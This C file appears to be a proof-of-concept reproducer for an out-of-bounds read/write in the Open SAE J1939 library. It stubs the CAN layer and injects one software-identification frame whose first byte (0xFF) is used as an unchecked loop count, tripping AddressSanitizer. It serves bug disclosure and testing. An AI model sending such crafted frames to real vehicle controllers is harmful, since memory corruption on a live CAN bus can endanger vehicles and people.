/* open-sae-j1939 software identification oob read/write
 * send one software id response frame (pgn 0x18feda) and data[0] gets used
 * as the loop count with no bounds check. build with asan and it trips. */

#include <stdint.h>
#include <string.h>
#include "Open_SAE_J1939.h"
#include "Hardware.h"

static uint32_t id;
static uint8_t frame[8];
static int pending;

/* fake the can layer so we can hand it exactly one frame */
bool CAN_Read_Message(uint32_t *out_id, uint8_t data[]) {
	if (!pending) return false;
	*out_id = id;
	memcpy(data, frame, 8);
	pending = 0;
	return true;
}

/* the rest are just stubs so it links */
ENUM_J1939_STATUS_CODES CAN_Send_Message(uint32_t i, uint8_t d[]) { (void)i; (void)d; return STATUS_SEND_OK; }
ENUM_J1939_STATUS_CODES CAN_Send_Request(uint32_t i, uint8_t d[]) { (void)i; (void)d; return STATUS_SEND_OK; }
void CAN_Delay(uint8_t m) { (void)m; }
void CAN_Set_Callback_Functions(void(*a)(uint32_t,uint8_t,uint8_t[]),void(*b)(uint32_t*,uint8_t[],bool*),void(*c)(uint32_t,uint8_t,uint8_t[],bool),void(*d)(uint8_t)) { (void)a;(void)b;(void)c;(void)d; }
void FLASH_EEPROM_RAM_Memory(uint16_t*a,uint8_t b,uint8_t*c,uint32_t*d,uint8_t*e,uint16_t*f,uint8_t g[]) { (void)a;(void)b;(void)c;(void)d;(void)e;(void)f;(void)g; }
bool Save_Struct(uint8_t d[], uint32_t l, char f[]) { (void)d;(void)l;(void)f; return true; }
bool Load_Struct(uint8_t d[], uint32_t l, char f[]) { (void)d;(void)l;(void)f; return true; }

int main(void) {
	static J1939 j1939;
	memset(&j1939, 0, sizeof(j1939));

	/* id0=0x18 id1=0xfe da=0xda -> software identification response.
	 * first payload byte is the count. 0xff = 255 fields. */
	id = 0x18FEDA01u;
	uint8_t f[8] = { 0xFF, 1, 2, 3, 4, 5, 6, 7 };
	memcpy(frame, f, 8);
	pending = 1;

	Open_SAE_J1939_Listen_For_Messages(&j1939);
	return 0;
}
